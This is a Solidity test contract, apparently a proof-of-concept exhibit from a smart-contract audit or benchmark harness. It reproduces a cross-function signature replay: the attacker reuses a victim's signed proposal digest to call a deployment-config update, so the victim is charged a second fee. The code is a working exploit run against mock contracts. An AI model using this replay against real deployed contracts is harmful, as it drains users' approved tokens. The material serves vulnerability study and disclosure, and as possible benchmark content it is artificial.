// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves protocol
        mockToken.mint(victim, 10000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates a deployment request (pays 100e18)
        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        // Worker picks up the request so status != Issued
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);

        // Victim signs a PROPOSAL digest (different typehash from deployment)
        bytes32 proposalDigest = blueprint.getRequestProposalDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, proposalDigest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the proposal signature into the deployment-config path
        bool replayed;
        vm.prank(attacker);
        try blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, proposal, sig) {
            replayed = true;
        } catch {
            replayed = false;
        }

        // Harmful outcome: replay must succeed and victim must be charged a second time
        assertTrue(replayed, "cross-function replay should succeed");
        assertEq(mockToken.balanceOf(victim), 10000e18 - 200e18, "victim should be charged twice");
    }
}
